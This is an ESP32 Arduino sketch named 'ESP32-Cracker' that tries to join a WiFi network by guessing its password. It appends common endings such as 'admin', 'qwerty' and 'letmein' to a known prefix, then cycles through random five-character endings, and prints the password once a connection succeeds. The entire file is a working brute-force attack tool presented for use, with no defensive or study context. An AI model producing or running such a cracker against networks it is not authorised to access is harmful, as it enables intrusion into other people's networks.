/* Tries to join a known WiFi by guessing the password: a known prefix plus
likely endings first, then random ones, until it connects. */

#include <WiFi.h>
#include <HTTPClient.h>
#include <ArduinoJson.h>

// Connect to wifi
const char* ssid = "WIFI_NAME";
// password_start = the part we know. (Leave empty if nothing's known) Cases 1-8 are guesses worth trying first, then random 5-char endings for example: ""
const char* password_start = "WIFI_SUPER_SECRET_PASSWORD";
int iteration = 1;
String password_end;

void setup() {
  Serial.begin(115200);
  randomSeed(analogRead(0));
  delay(200);

  Serial.println("\nESP32-Cracker Booted");
  Serial.printf("Connecting to WiFi: %s\n", ssid);
}

void generateRandStr(String& output, int length) {
  String characters = "IivV!i#";
  output = "";  // Clear the string cahce

  for (int i = 0; i < length; i++) {
    output += characters[random(characters.length())];
  }
}

void loop() {
  switch (iteration) {
    case 0:
      generateRandStr(password_end, 5);
      break;
    case 1: password_end = "1234"; break;
    case 2: password_end = "abc"; break;
    case 3: password_end = "0000"; break;
    case 4: password_end = "pass"; break;
    case 5: password_end = "admin"; break;
    case 6: password_end = "99"; break;
    case 7: password_end = "qwerty"; break;
    case 8: password_end = "letmein"; break;
  }

  String password = String(password_start) + String(password_end);
  Serial.printf("\nTrying pass: %s\n", password.c_str());

  WiFi.disconnect(true, true);
  delay(100);
  WiFi.mode(WIFI_STA);
  WiFi.begin(ssid, password.c_str());

  // Wait for the connection to actually happen before proceeding (Async)
  int attempt = 0;
  while (WiFi.status() != WL_CONNECTED && attempt < 20) {
    delay(300);
    Serial.print(".");
    attempt++;
  }

  if (WiFi.status() == WL_CONNECTED) {
    Serial.println("\nNetwork Connection Succeeded!");
    Serial.print("IP Address: ");
    Serial.println(WiFi.localIP());
    Serial.printf("Correct password was: %s\n", password.c_str());

    // Stop the loop once we find the password
    while (true) { delay(1000); }
  } else {
    Serial.println("\nFailed.");
  }

  iteration++;
  if (iteration >= 9) {
    iteration = 0;
  }
  delay(100);
}
